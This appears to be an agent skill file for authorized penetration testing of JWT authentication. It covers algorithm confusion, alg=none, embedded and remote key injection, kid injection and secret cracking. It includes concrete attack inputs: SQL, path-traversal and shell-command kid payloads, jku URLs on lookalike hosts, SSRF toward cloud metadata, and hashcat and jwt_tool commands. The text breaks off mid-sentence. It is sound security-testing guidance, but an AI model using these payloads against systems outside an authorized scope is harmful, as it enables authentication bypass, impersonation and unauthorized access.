---
name: offensive-jwt
description: Test JSON Web Token implementations for algorithm confusion, weak secrets, key handling flaws, and claim tampering during authorized security assessments of web and API targets.
---

# JWT Attacks

Break JWT authentication the way real implementations fail: confused algorithms, trusted headers, weak secrets, and claims the server never re-checks.

## Overview
**Level:** <kbd>Operator</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

A JSON Web Token is three base64url segments joined by dots: a header that
names the algorithm and key hints, a payload of claims, and a signature that is
supposed to prove the first two segments were issued by a trusted party and
never modified. Every JWT attack is a way of making a server accept a token
whose signature does not actually prove that.

Implementations fail in predictable places:

- The server lets the token choose its own verification algorithm.
- The server verifies with the wrong kind of key, or with a key the attacker
  can supply, fetch, or guess.
- The signing secret is weak, leaked, reused, or left at a default value.
- The server checks the signature but never validates the claims inside:
  expiry, issuer, audience, subject, or token type.
- The server accepts tokens from the wrong issuer, the wrong tenant, or a
  sibling application that shares a key.
- Library defaults are permissive, and application code never tightened them.

The practical consequence is usually severe. A forged token can impersonate
any user, elevate a role claim to administrator, extend a session indefinitely,
or cross from a low-privilege application into a high-privilege one. JWT flaws
are rarely "medium" findings once a forged token is accepted by a real
protected endpoint.

Testing JWT security is methodical rather than exotic. Collect genuine tokens,
decode them, map exactly how the server verifies them by changing one element
at a time, and record which mutations are accepted and which are rejected. The
server's accept/reject behaviour is a map of its verification logic, and each
accepted mutation narrows the forgery that will work. Work from the least
invasive mutations (claim edits with an invalid signature) toward full forgery
(unsigned tokens, re-signed tokens, attacker-keyed tokens), and prove impact
only with test accounts you own.

> **The principle:** Only the third proves a verification failure.

Separate three results that are often blurred: a token can be decoded (by design, not a finding), a token can contain sensitive data (an exposure finding), and a modified or forged token can be accepted (an authentication bypass).

## When to use

Use this skill when:

- An application authenticates with Bearer tokens that have three segments.
- A mobile app, SPA, or API client stores JWTs and sends them to an API.
- A session, SSO, or federation flow issues JWT access or ID tokens.
- A previous review found tokens with long lifetimes, rich role claims, or
  embedded user data.
- A target uses a well-known identity library or framework whose JWT defaults
  have never been audited.
- Tokens appear in URLs, logs, referrals, or third-party analytics, raising
  theft and replay questions alongside forgery questions.
- Microservices validate tokens independently and may not validate them the
  same way.
- An engagement explicitly includes authentication bypass or privilege
  escalation testing.

Do not use this skill when:

- The tokens in use are opaque reference tokens with no client-readable
  segments; test the introspection and session handling instead.
- The scope excludes authentication testing or the accounts involved.
- The only available tokens belong to real users and no test account can be
  created. Decode-only analysis may still be in scope; forgery attempts are
  not.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** Record the target, scope, and permission in writing BEFORE any active step.

Before testing any token, capture:

| Field | What to record |
|---|---|
| Target | Hosts, API base paths, and services that accept the tokens |
| Issuer | The identity provider or service that signs the tokens |
| Permission | Who authorized authentication testing, and in what document |
| Test accounts | Accounts created for this work, with their roles and IDs |
| Token types | Access, ID, refresh, and any custom token types in scope |
| Prohibited actions | Accounts, roles, or endpoints that must not be targeted |
| Impersonation rule | Forgery may target only your own test accounts unless the scope explicitly says otherwise |
| Data rules | How captured tokens are stored, redacted, and destroyed |
| Time window | Approved testing hours for active forgery attempts |
| Escalation contact | Who to notify if a forged token affects a real session |

Authorization rules for this skill:

- Authorized use only. A token you can decode is not permission to forge one.
- Forge tokens that impersonate only your own test accounts by default. Proving
  acceptance with your own elevated test token proves the flaw completely;
  impersonating a real user adds harm, not evidence.
- Never use a cracked secret or forged token to access real user data. Stop at
  the first protected response that proves acceptance.
- Treat every captured token as a live credential: store it securely, redact
  it in reports, and never paste real tokens into third-party online decoders.
- Crack secrets only against tokens issued for the engagement, and run
  cracking locally on your own hardware, not on the target.
- If a forged token unexpectedly grants access beyond the test scope, stop,
  preserve the evidence, and notify the escalation contact before continuing.
- Keep a mutation log: every token variant sent, the endpoint it was sent to,
  and the response. JWT findings are only credible when they are reproducible.

## Workflow

```mermaid
flowchart LR
    A["1 · Collect and decode genuine tokens"] --> B["2 · Map verification behaviour"] --> C["3 · Test algorithm handling"] --> D["4 · Test key handling"] --> E["5 · Test secret strength"] --> F["6 · Test claim validation"] --> G["7 · Prove impact with test accounts"] --> H["8 · Report and support retest"]
```

### Phase 1 - Collect and decode genuine tokens

1. Create test accounts at each privilege level available to you.
2. Capture genuine tokens for each account and each token type.
3. Decode header and payload locally; record alg, kid, typ, and every claim.
4. Note token lifetimes, issuers, audiences, and key identifiers.
5. Map which endpoints accept which token types.

### Phase 2 - Map verification behaviour

1. Send each genuine token to a protected endpoint and record the baseline
   success response.
2. Send the same token with a corrupted final signature character.
3. Send the token with one payload character changed, signature untouched.
4. Send the token with the signature segment removed entirely.
5. Record the exact error, status code, and timing for each rejection; error
   differences reveal how much of the verification pipeline ran.

### Phase 3 - Test algorithm handling

1. Set the header alg to none with an empty signature and test acceptance.
2. Test case and spelling variants of the none algorithm.
3. If the genuine token is asymmetric, test algorithm downgrade to a symmetric
   algorithm using the public key as the signing secret.
4. Test whether the server honours an alg value that differs from its own
   issued tokens at all.
5. Record which library-style error messages appear; they identify the stack.

### Phase 4 - Test key handling

1. Inspect kid, jku, and x5u header parameters for attacker influence.
2. Test kid values pointing to predictable files, empty values, and injection
   characters, using only benign markers.
3. Test whether a token signed with a key from your own test JWKS endpoint is
   accepted when jku or x5u can be redirected.
4. Compare key identifiers across environments and sibling applications.
5. Check whether tokens from a development or staging issuer are accepted in
   production.

### Phase 5 - Test secret strength

1. Try a short list of default and vendor-documented secrets first.
2. Try secrets derived from the target: product name, company name, hostnames,
   and values seen in public configuration or error messages.
3. Run an offline dictionary attack against one captured token signature with
   a standard password wordlist, locally and time-boxed.
4. If a secret falls, re-sign an unmodified token and confirm acceptance
   before changing any claim.
5. Record the secret's source category in the report, never its raw value in
   shared channels.

### Phase 6 - Test claim validation

1. Edit one claim at a time and re-test with a validly signed token if you
   have a working signing path, or note where claim tests are blocked by
   signature verification.
2. Test expiry, not-before, issuer, audience, subject, role, scope, tenant,
   and token-type claims as detailed in the Techniques section.
3. Test tokens issued for one service against sibling services.
4. Test refresh and access token interchangeability.
5. Record which claims the server clearly never inspects.

### Phase 7 - Prove impact with test accounts

1. Forge or modify a token for your own low-privilege test account.
2. Elevate the role or change the subject to your own second test account.
3. Call one protected endpoint and record the accepted response.
4. Stop there. One accepted forged request is a complete proof.
5. Re-run the same request with the genuine token to show the contrast.

### Phase 8 - Report and support retest

1. Assemble the mutation log into a minimal reproduction sequence.
2. Identify the precise verification failure for each finding.
3. Provide the defence fix mapped to that failure, not generic advice.
4. Supply the forged test token recipe so a reviewer can retest after the fix.
5. Confirm your stored tokens and cracked material are destroyed or archived
   per the data rules.

## Techniques

### Algorithm none attacks

The none algorithm means "no signature". A server that accepts it accepts
anyone's claims.

| Variant | Header change | Signature segment | Signal of success | Edge case |
|---|---|---|---|---|
| Classic none | alg set to none | Empty, trailing dot kept | Protected endpoint returns 200 | Some servers reject empty but accept missing segment |
| Case variants | None, NONE, nOnE | Empty | Acceptance on any variant | Strict libraries compare case-sensitively and are safe |
| Missing signature | alg unchanged | Segment removed | Acceptance means signature never checked | Some gateways strip empty segments before the app |
| Blank signature | alg unchanged | Whitespace or null byte | Acceptance | Rare parser quirk; note the exact bytes used |
| none with kid | alg none plus a valid kid | Empty | Acceptance shows kid lookup precedes alg checks | May indicate a custom verifier |

Testing notes: keep the trailing dot structure unless the variant is the
missing-segment form; test none against every validating service, not just
the main API; a distinct "algorithm not allowed" 401 is a healthy negative.

### Algorithm confusion: RS256 to HS256

When a token is signed with an asymmetric algorithm, the server verifies with
a public key. If the server can be made to treat that public key as a
symmetric HMAC secret, the attacker signs with material anyone can obtain.

| Step | Action | What it proves |
|---|---|---|
| 1 | Obtain the public key from the JWKS endpoint, a certificate, or docs | The key material is public, as designed |
| 2 | Re-encode the key exactly as the server-side library would load it | Byte format is the usual failure point |
| 3 | Set alg to HS256 and sign the token with the public key bytes | Tests whether the verifier follows token alg |
| 4 | Submit to a protected endpoint | Acceptance proves key-type confusion |
| 5 | Vary key formatting (PEM with/without headers, trailing newline) | Identifies the exact library behaviour |

| Condition | Likelihood of success | Notes |
|---|---|---|
| Server selects algorithm from the token header | High | Root cause of the classic confusion attack |
| Library API takes one key object for all algorithms | High | Common in older or loosely typed stacks |
| Server pins the algorithm in configuration | Low | Correct defence; record as a negative |
| Separate keys per algorithm enforced by key ID | Low | kid binding to key type defeats confusion |

Edge cases:

- The exact byte representation of the public key matters. Try the PEM block
  as served, the raw base64 body, and forms with and without a trailing
  newline before concluding the attack fails.
- Some servers fetch the key per kid; a forged kid that resolves to a
  symmetric key in the same store can produce the same result by a different
  route.

### Weak and default secret cracking (HS256 / HS384 / HS512)

Symmetric tokens are only as strong as the shared secret.

| Source of candidate secrets | Examples of the category | Testing approach |
|---|---|---|
| Vendor defaults | Documented example secrets in framework docs | Try first; they are few and cheap to test |
| Tutorial values | Secrets copied from popular walkthroughs | Include in a small curated list |
| Target-derived words | Product, company, hostname, project names | Build a small custom list per engagement |
| Leaked configuration | Public repos, exposed env files, mobile apps | Use only material lawfully obtained in scope |
| Standard wordlists | Large password dictionaries | Offline cracking, time-boxed |
| Rule-based mutations | Capitalization, suffixes, years, leetspeak | Apply to target-derived base words |

Cracking method: extract the signing input (header.payload) and expected
signature from one genuine token; verify your setup recovers a secret you
control on a self-made token; run the dictionary attack locally, never against
the live server; on success, re-sign the unmodified genuine token and confirm
acceptance before altering any claim, so rejections are attributable.

Signals and interpretation:

| Observation | Interpretation |
|---|---|
| Secret found in a small wordlist within minutes | Secret is human-chosen and weak |
| Secret equals a documented default | Deployment never changed the example config |
| Same secret works across environments | Secret reuse; rotation and scoping failure |
| No hit after a time-boxed large list | Report as "not cracked within effort", never as "strong" |

### Key identifier (kid) attacks

The kid header tells the server which key to use. If it is trusted naively,
the attacker chooses the key.

| Variant | Technique at proof level | Signal | Edge case |
|---|---|---|---|
| Path traversal kid | kid containing ../ sequences toward a known empty or predictable file | Token signed with empty or known content accepted | Only test with benign known-content files |
| SQL injection kid | kid containing a quote and a UNION-style marker | Server error or acceptance with attacker-known key value | Error-based evidence is enough; do not extract data |
| Command injection kid | kid containing shell metacharacters | Timing or error change | Stop at the first behavioural signal |
| Empty / missing kid | Remove kid entirely | Server falls back to a default key | Fallback key may be a documented default |
| Unknown kid | Random kid value | Server ignores kid and uses its only key | Harmless alone; matters with multi-key stores |
| kid to attacker key file | kid as a URL or absolute path to hosted content | Server loads attacker key material | Rare, but critical when present |

### jku and x5u header injection

These headers tell the server where to fetch the verification key set or
certificate. If the server follows them without an allowlist, the attacker
hosts the keys.

| Variant | Condition | Proof approach | Edge case |
|---|---|---|---|
| jku redirect | Server fetches the JWKS from the token's jku | Host a test JWKS, sign with your key, submit | Domain allowlist may permit subdomains only |
| jku URL tricks | Allowlist checked by substring or prefix | Test lookalike hosts and URL parsing quirks | Redirects from an allowed host may be followed |
| x5u redirect | Server fetches a certificate from x5u | Host a test certificate matching your key | Certificate chain validation may still apply |
| x5c substitution | Attacker supplies the certificate inline | Token carries its own verification cert | Server must also skip chain validation to fall |

Proof discipline: use a fresh key pair created for the engagement, impersonate
only your test account, and log the target fetching your JWKS; that fetch is
strong evidence the server trusted the header.

### Claim tampering

Signature failures block naive claim edits, so claim tests either follow a
working forgery or reveal that signature verification is absent.

| Claim | Tamper to test | What acceptance proves | Risk if unvalidated |
|---|---|---|---|
| sub | Replace with your second test account's ID | Subject never bound to the signature check | Full impersonation |
| role / roles | Add an administrator role | Authorization reads claims blindly | Privilege escalation |
| scope / permissions | Add write or admin scopes | Scope enforcement trusts the token | API-wide access expansion |
| exp | Extend far into the future | Expiry not checked | Sessions that never die |
| nbf | Move into the past | Not-before not checked | Early use of stolen tokens |
| iat | Backdate | Issued-at sanity not checked | Replay of old tokens |
| iss | Replace with an attacker or sibling issuer | Issuer not pinned | Cross-provider token forgery |
| aud | Replace with another service's audience | Audience not checked per service | Cross-service token reuse |
| tenant / org | Switch to another tenant ID | Tenant isolation trusts claims | Cross-tenant data access |
| typ | Swap access and ID or refresh token types | Token type not enforced | Refresh tokens used as access tokens |
| email_verified etc. | Flip verification flags | Step-up state trusts claims | Account recovery bypass |
| Custom business claims | Edit plan, quota, region, feature flags | Business logic trusts claims | Paid features unlocked free |

Claim-testing notes: change one claim per token (a rejected multi-edit token
tells you nothing), keep all other claims identical to a genuine token, and
record per-claim outcomes in a matrix; partial results are meaningful.

### Token confusion across services and issuers

| Variant | Setup | Signal | Why it happens |
|---|---|---|---|
| Sibling app token | Token from a low-value app sharing the issuer | Accepted by the high-value API | Audience never checked |
| Staging token in prod | Token from the staging issuer | Accepted in production | Same keys and issuer config copied |
| ID token as access token | Present the OIDC ID token to the API | API accepts it as a Bearer token | Type and audience both unchecked |
| Access token at userinfo-style endpoints | Present token to identity endpoints | Data returned beyond intended scope | Endpoints assume any valid token suffices |
| Refresh token replay | Reuse a refresh token after rotation | New tokens issued again | Rotation without reuse detection |
| Old token after password change | Use a pre-change token | Still accepted until expiry | No revocation or version check |
| Old token after logout | Use a logged-out token | Still accepted | Stateless validation with no denylist |

### Signature stripping and parser differentials

| Variant | What changes | Signal | Edge case |
|---|---|---|---|
| Truncated signature | Signature shortened | Acceptance means loose comparison | Very rare in maintained libraries |
| Extra segment | A fourth segment appended | Acceptance reveals a lenient parser | Gateway and app may parse differently |
| Duplicate header fields | Two alg values in the header JSON | Servers disagree on which wins | JSON parser differential between layers |
| Non-canonical base64 | Padding or alphabet variations | One layer decodes, another rejects | Useful mainly as a parser map |
| Unicode in claims | Confusable characters in identifiers | Account matching behaves unexpectedly | Depends on downstream comparison logic |
| Oversized token | Very large claim values | Parser or header-size failures | Availability note only; do not stress |
| alg as non-string | alg set to a number, array, or object | Crash or fallback behaviour | Error evidence only; keep it benign |

### Sensitive data in tokens

Decoding is not an attack, but token contents are a finding on their own when
they expose data to anyone who can read the token, including logs and browsers.

| Data type | Example claims | Why it matters |
|---|---|---|
| Personal data | Email, phone, full name, address | Tokens are logged and stored widely |
| Internal identifiers | Database IDs, internal usernames | Aids further attacks on other endpoints |
| Authorization detail | Full permission lists, group memberships | Reveals the privilege model to attackers |
| Secrets | API keys, session secrets, reset flags | Token theft becomes credential theft |
| Business data | Plan, billing state, feature entitlements | Supports targeted claim tampering |

Also assess delivery and storage: tokens in URLs leak into logs and referrers,
tokens in local storage are readable by any script on the origin, and tokens
without expiry turn any leak into a permanent credential.
## Tooling

Terminal:

- A local base64url decode one-liner (base64 with URL-safe translation and
  padding restored) for header and payload inspection without third-party
  sites.
- jq to pretty-print decoded JSON and diff genuine against mutated claims.
- openssl for generating test key pairs, inspecting certificates and public
  keys, and producing HMAC and RSA signatures by hand.
- A local JWT library in a scripting language for building precise token
  variants: custom headers, raw key bytes, and deliberate malformations.
- hashcat or John the Ripper in HMAC-SHA256 mode for offline, time-boxed
  secret cracking against a captured token, run locally.
- python3 with a small HTTP server, or any static host you control, for
  hosting a test JWKS during jku and x5u testing, with access logging enabled.

Browser:

- Developer tools application and network panels to find where tokens are
  stored, how they are sent, and which endpoints receive them.
- A clean profile per test account so tokens never cross between accounts.
- Local-only decoding in the browser console for quick inspection; never paste
  real tokens into online decoder websites.

Burp Suite via Burp MCP:

- Proxy history to collect genuine tokens across flows: login, refresh,
  password change, and privilege changes.
- Repeater to send mutated tokens one change at a time and compare responses.
- Comparer to diff accept and reject responses precisely.
- Decoder for quick base64url segment checks inside the testing environment.
- Extensions conceptually: JWT-focused extensions that flag alg, kid, and
  claim issues can speed triage, but every flag must be verified manually
  with a controlled mutation before it is reported.

JWT tooling:

- A dedicated JWT command-line tool for signing, verifying, and cracking
  workflows in one place; configure it with your own keys and wordlists.
- jwt.io-style local decoding is acceptable only when run locally or offline;
  the public website is not a safe place for live tokens.
- Custom scripts for the confusion attack, where the exact public-key byte
  format must be iterated quickly.
- A mutation log template: variant, header, changed claims, endpoint, status,
  and response summary for every token sent.

## Deep dive: the algorithm confusion family

The confusion family shares one root cause: the verifier's behaviour is
influenced by attacker-controlled header fields. RFC 8725 (JSON Web Token
Best Current Practices) sections 3.1 and 3.2 name this directly — verifiers
must use an explicit allow-list of algorithms and must not let the token
select among key types. Every variant below is a different way of smuggling
that influence past a verifier that only looks compliant.

### alg=none variants and encoding tricks

The none attack fails or succeeds at three layers: the JSON parser, the
algorithm comparator, and the signature-segment parser. Test each layer
separately so a rejection tells you which layer caught it.

| Variant | Exact construction | Layer probed |
|---|---|---|
| `none` + empty sig | Header `{"alg":"none","typ":"JWT"}`, token ends with a trailing dot | Comparator + segment parser |
| Case permutations | `None`, `NONE`, `nOnE`, `noNe` | Comparator strictness (case-sensitive compare is safe; case-insensitive normalisation without an allow-list is not) |
| `none` with signature bytes present | alg none but a non-empty third segment | Verifiers that check "signature present" before checking alg |
| Whitespace padding | `"alg":" none"`, `"alg":"none "`, `"alg":"none\t"` | JSON string handling vs. trimmed comparison |
| Unicode escape in JSON | `"alg":"non\u0065"` in the raw header JSON | Parsers that decode escapes before comparison vs. raw-string comparators in a gateway |
| Duplicate alg keys | `{"alg":"HS256","alg":"none"}` in one header object | JSON duplicate-key policy (first-wins vs. last-wins) between gateway and app |
| Missing third segment | Only `header.payload`, no trailing dot | Segment-count validation; some split-based parsers treat 2 segments as "unsigned but well-formed" |
| Extra dot | `header.payload.` plus a fourth empty segment | Split-based parsers that ignore trailing empty fields |

Construction detail that matters: build these tokens by hand (base64url of
the exact header JSON you want), not with a JWT library — libraries refuse
to emit malformed headers, and the malformation is the test. The Python
lab scripts below include a raw builder for exactly this reason.

Interpretation discipline: a 401 with "algorithm not allowed" means the
allow-list ran. A 401 with "signature verification failed" on an alg=none
token means the verifier proceeded into signature checking with no key —
record the exact error string; it identifies the library and often its
version family.

### RS256 to HS256: public-key-as-HMAC-secret in depth

The confusion works because an RSA public key in PEM form is just bytes,
and HMAC accepts arbitrary bytes as a secret. The verifier bug is calling
a generic `verify(token, key)` API where the same key object is fed to
whichever algorithm the header names. The attacker's only real work is
byte-exactness: the HMAC secret must be the exact byte sequence the
server's key loader produces from its public key material.

Byte formats to try, in order, each as a separate logged mutation:

1. The PEM block exactly as published (from JWKS-converted PEM or the
   `x5c` certificate), including header/footer lines and final newline.
2. The same PEM with the trailing newline stripped.
3. The same PEM with CRLF line endings instead of LF.
4. The raw base64 body of the PEM (no header/footer, no newlines).
5. The DER bytes of the SubjectPublicKeyInfo (what you get from
   `openssl pkey -pubin -in pub.pem -outform DER`).
6. If the server exposes the key as a JWK, the exact `n`/`e` JSON
   serialisation the server-side loader would rebuild — rarely the winner,
   but cheap to test.

Recovering a PEM from a JWKS: fetch `/.well-known/jwks.json`, take the key
whose `kid` matches the genuine token, and rebuild the PEM with a library
(`jwt.algorithms.RSAAlgorithm.from_jwk_data` then export), or convert the
`x5c` entry by wrapping its base64 in certificate PEM markers and running
`openssl x509 -in cert.pem -pubkey -noout`. The lab script below performs
the JWKS-to-PEM conversion in code.

Failure analysis: if all six formats are rejected with signature errors
(rather than algorithm errors), the verifier probably does pin the
algorithm per key but you have not proven it — a key-typed verifier and a
wrong-byte-format attempt produce identical responses. State the result as
"confusion not achieved across six key encodings", never as "not
vulnerable", unless you can also show an algorithm-rejection error for the
HS256 header itself.

### Embedded jwk header injection

RFC 7515 section 4.3 defines the `jwk` header parameter: the token carries
its own public key. It exists for niche rollover cases and is catastrophic
when a general-purpose verifier honours it for arbitrary tokens: the
attacker generates a fresh key pair, signs with the private half, embeds
the public half, and the verifier checks the token against the key the
token itself supplied — a self-signed assertion of its own authenticity.

Test procedure:

1. Generate an RSA (and separately, an EC P-256) key pair for the
   engagement.
2. Build a token for your test account, sign it with the private key, and
   embed the public key as a `jwk` header parameter.
3. Submit. Acceptance is a complete verification bypass: no server-side
   key material was involved at all.
4. Also test the degraded variant: embed a `jwk` whose `kid` matches a
   legitimate server key ID. Some verifiers look the `kid` up, find
   nothing contradictory, and still fall back to the embedded key.

Any verifier that accepts an embedded `jwk` from an untrusted token fails
RFC 8725 section 3.2 outright. There is no legitimate configuration in
which a public API should honour it.

### jku and x5u: URL attacks and SSRF-to-JWKS

Where `jwk` embeds the key, `jku` (JWK Set URL, RFC 7515 section 4.2) and
`x5u` (X.509 URL, section 4.2 as well via RFC 7517 conventions) point the
verifier at a URL to fetch the key from. The attack surface is therefore
twofold: key substitution and server-side request forgery.

Key-substitution tests, in escalating order:

| Test | Construction | What it distinguishes |
|---|---|---|
| Plain redirect | `jku` set to your hosted JWKS URL, token signed with your key, matching `kid` in both | No allow-list at all |
| Subdomain lookalike | `jku` on `issuer.example.evil.example` or `evil-issuer.example` | Allow-list implemented as substring/suffix match on the string rather than parsed-host comparison |
| Allowed-host path abuse | `jku` on the real issuer host but a path you control (open redirect, user-content path, misconfigured bucket) | Host-only allow-list with no path constraint |
| Redirect chain | Your URL on an allowed host 302-redirects to your JWKS elsewhere | Fetcher follows redirects without re-validating the final URL |
| URL parser quirks | `https://issuer.example@evil.example/jwks.json`, embedded credentials, `@` confusion, trailing-dot hostnames, mixed case scheme | String-prefix checks vs. real URL parsing |
| Scheme downgrade | `http://` instead of `https://` on an allowed host | Fetcher accepts plaintext key transport |

SSRF dimension: even when key substitution fails (the fetched keys are
rejected because the `kid` does not match, or chain validation runs), the
fetch itself may be exploitable. Point `jku` at internal addresses in a
lab or explicitly in-scope environment — cloud metadata endpoints,
internal admin ports — and observe timing and error differences. A
verifier that fetches arbitrary URLs from token headers is an SSRF
primitive regardless of whether the JWT attack completes. Log every fetch
your server receives: source IP, User-Agent, and timing identify the
fetching component (gateway vs. application vs. dedicated auth service)
and are report-grade evidence.

Defence-relevant detail for the report: RFC 8725 section 3.2 requires
that `jku`/`x5u` values, if supported at all, be restricted to HTTPS URLs
whose hosts match a configured allow-list, and that fetched keys still be
matched against expected `kid` values. "We fetch but validate the chain"
is not a defence for `jku`, because a JWKS has no chain to validate.

### kid injection in depth

The `kid` value reaches more sinks than any other header field, because
key lookup is implemented with whatever the stack makes easy: a database
query, a filesystem path, a map lookup, occasionally a shell command in
legacy tooling. Test each sink class with benign markers only.

**SQL injection via kid.** If key lookup is `SELECT key FROM keys WHERE
kid = '<kid>'`, a kid of `' UNION SELECT 'attacker-controlled-secret' -- `
(with the exact comment and quoting style adjusted to the observed error
behaviour) makes the database return a string the attacker chose as the
verification key. The attacker then signs with that exact string as an
HMAC secret. Proof standard: acceptance of a token signed with the
injected string, or a database error that changes when the quote is
balanced vs. unbalanced. Do not extract table data; the injection point
is the finding.

**Path traversal via kid.** If keys are loaded from files named by kid
(`keys/<kid>.pem`), then `kid` values such as
`../../../../dev/null` (key = empty bytes) or a traversal to any file
whose content is known and stable (a static text file served by the app,
`/proc/sys/kernel/hostname` in a lab) turn file contents into an HMAC
secret. Sign with the exact file bytes — including whether a trailing
newline is present, which you determine by trying both. This is also the
route by which kid becomes an arbitrary-file-read oracle: differential
errors between "file exists, wrong key" and "file missing" leak path
existence even when no signature ever validates.

**Command injection via kid.** Rare in modern stacks, present in shell
wrappers and legacy key-fetch scripts: kid values containing `;`, `$(...)`,
or backtick markers. Proof standard is a timing or error differential
only — a kid of `x'; sleep 5; '` in a lab, or an out-of-band DNS lookup
to a domain you control. Stop at the first signal.

**kid as a map key with prototype/type quirks.** In loosely typed stacks,
kid values like `__proto__`, empty string, or JSON non-strings (number,
array, object in the header) can hit fallback branches: default key,
first key in the set, or no key at all with verification skipped. Send
each as its own mutation and record which branch the error message
implies.

### x5c injection

The `x5c` header carries a certificate chain inline, base64-DER per
certificate (note: standard base64, not base64url, per RFC 7515 section
4.2). The attack mirrors embedded `jwk`: generate a self-signed
certificate for your own key, place it in `x5c`, sign with the private
key. It succeeds only if the verifier extracts the public key from the
leaf certificate without validating the chain to a trusted root — but
that is exactly what several library "get key from header" helpers did
historically, because `x5c` looks authoritative. Test both a self-signed
leaf and a leaf under a self-issued CA chain you create; acceptance of
either is a full bypass, and acceptance of the chain variant but not the
leaf tells you partial chain logic exists and is worth one more mutation
(expired dates on the leaf, wrong CN) before you conclude.

## Deep dive: weak-secret cracking workflow

### hashcat mode 16500, used properly

hashcat mode 16500 is the dedicated JWT mode: it takes the complete token
(`header.payload.signature`) as the hash input and tests candidate
secrets by recomputing the HMAC and comparing signatures. It handles
HS256, HS384, and HS512 automatically based on signature length.

```bash
# One genuine captured token per line in the hash file
printf '%s\n' 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ0ZXN0LWFjY3QtMDIiLCJyb2xlIjoidXNlciIsImV4cCI6MTc2NTU4NDAwMH0.fqfkMS8tjJq2k4IWI1Qiw94P95pfJYr0D9sVRKEP6aA' > lab-token.txt

# Straight dictionary attack
hashcat -m 16500 -a 0 lab-token.txt /usr/share/wordlists/rockyou.txt

# Dictionary + rules (catches capitalisation, year suffixes, leetspeak)
hashcat -m 16500 -a 0 lab-token.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Show any recovered secret for this hash file
hashcat -m 16500 lab-token.txt --show
```

Operational notes that separate a real run from theatre:

- Verify the rig first: mint a token with a secret you choose (the lab
  script below does this), confirm hashcat recovers it from a wordlist
  containing that secret, and only then run against the captured token. A
  mis-encoded hash file fails silently as "no hits".
- The token in the hash file must be byte-exact: no trailing whitespace
  beyond the newline, no line wrapping from a terminal paste. Check with
  `wc -c` against the token length you expect.
- Time-box and record the run: wordlist name and size, ruleset, duration,
  and candidate rate (`hashcat --benchmark -m 16500` on your hardware) go
  in the report, so "not cracked" is quantified as "not in N candidates
  over T hours at R H/s", never as a strength claim.
- HS512 is not meaningfully harder to crack than HS256 for a weak secret:
  the bottleneck is candidate count, not the hash width. Do not let a
  report imply otherwise.

### jwt_tool dictionary mode

jwt_tool performs the same attack without GPU acceleration; it is the
right tool for small curated lists (defaults, target-derived words) where
hashcat's startup cost is pointless, and it verifies a found secret
against the token in the same run.

```bash
# Dictionary crack against a captured token
python3 jwt_tool.py eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ0ZXN0LWFjY3QtMDIiLCJyb2xlIjoidXNlciJ9.gtqRWTFzLXgWQVwekJIDi1Zh_yA2P6rmA1KEz8k2cRU -C -d /usr/share/wordlists/rockyou.txt

# Verify a single candidate secret against the token
python3 jwt_tool.py eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ0ZXN0LWFjY3QtMDIiLCJyb2xlIjoidXNlciJ9.gtqRWTFzLXgWQVwekJIDi1Zh_yA2P6rmA1KEz8k2cRU -C -p 'your-256-bit-secret'
```

### Secret provenance: where weak secrets actually come from

Cracking succeeds against provenance, not against entropy. Build the
candidate list from where the secret was likely born:

| Provenance | Concrete examples of the pattern | Where you lawfully find them |
|---|---|---|
| Framework/tutorial defaults | `your-256-bit-secret` (the jwt.io debugger default), `secret`, `mysecret`, `changeme`, `supersecret` | jwt.io defaults, library README examples, getting-started guides for the identified stack |
| Copied example code | Secrets appearing verbatim in high-traffic tutorials and Q&A answers for the target's framework | Public code search for the framework's signing call with a string literal |
| Environment leakage | `.env` files, `docker-compose.yml`, CI variables committed to public repos of the target organisation | In-scope public repositories and exposed-config findings from the wider assessment |
| Mobile/desktop client bundles | The secret shipped inside an APK/IPA/JS bundle because the client also "verifies" tokens | Static analysis of the in-scope client application |
| Target-derived | Product name, company name, hostname, project codename, with year/case/suffix mutations | Engagement knowledge; feed through hashcat rules rather than by hand |
| Cross-environment reuse | The staging secret, obtained legitimately from a staging token in scope, tried against production | Your own staging test accounts |

Report the provenance category when a secret falls. "Secret was the
jwt.io example default" is an actionable finding with an obvious fix;
"secret was weak" is not.

## Deep dive: signature verification implementation flaws

Some verifiers fail without any header trickery — the verification code
itself is wrong. Test these as plain mutations of a genuine token before
assuming the exotic routes are needed.

| Flaw class | Mutation | Mechanism |
|---|---|---|
| Empty signature accepted | Genuine header/payload, signature segment present but empty, alg unchanged | Verifier treats empty signature as "nothing to check" and skips comparison |
| Missing signature accepted | Third segment and its dot removed entirely | Split-based parsing yields two parts; verifier indexes defensively and defaults to accept |
| Null-byte truncation | Signature followed by `%00` and garbage in the raw request, or a signature segment that decodes with trailing zero bytes | C-string comparison stops at the null; or decoded-length mismatch ignored |
| Prefix comparison | Signature truncated to its first 8–16 characters | Verifier compares with a substring/`startsWith` check, sometimes introduced as a "tolerance" hack |
| Case-mangled signature | Signature segment with letter case flipped | base64url is case-sensitive; acceptance implies the verifier normalises or compares decoded-then-reencoded loosely |
| Timing side channel | No mutation — measure verification latency across many candidate signatures | Non-constant-time string comparison of the expected vs. supplied signature leaks prefix correctness byte by byte; only practical against local/lab verifiers, but its presence proves `==` was used on MACs instead of a constant-time compare |
| Verification skipped on error | Token with an unknown `kid` or malformed header field that makes key lookup throw | Exception handler returns "valid" or the middleware falls through to the handler on any exception (fail-open) |
| Decode-vs-verify API misuse | Any forged token at all | Application calls the library's *decode* function (which does not verify) and treats the returned claims as authenticated — the single most common real-world JWT bug |

Library-specific bypass classes, described by mechanism (test the
mechanism against the target's version; do not trust version banners):

- **python-jose, `options` handling and key-type leniency.** Older
  python-jose releases accepted mixed key/algorithm combinations more
  permissively than their documentation implied, and its `jwt.decode`
  historically made it easy to pass `options={"verify_signature": False}`
  patterns copied from examples into production paths. Mechanism to test:
  HS256 confusion against an EC/RSA deployment, and tokens with malformed
  `aud` types (array vs. string) that raise in one version and pass in
  another.
- **jsonwebtoken (Node), incomplete `algorithms` enforcement.** The
  long-standing failure pattern in the Node ecosystem was applications
  calling `jwt.verify(token, secret)` without the `algorithms` option,
  letting the token's header drive verification — enabling both none (in
  very old versions) and RS→HS confusion. A second class: `verify`
  accepting a key *callback* whose error path returned an attacker-keyed
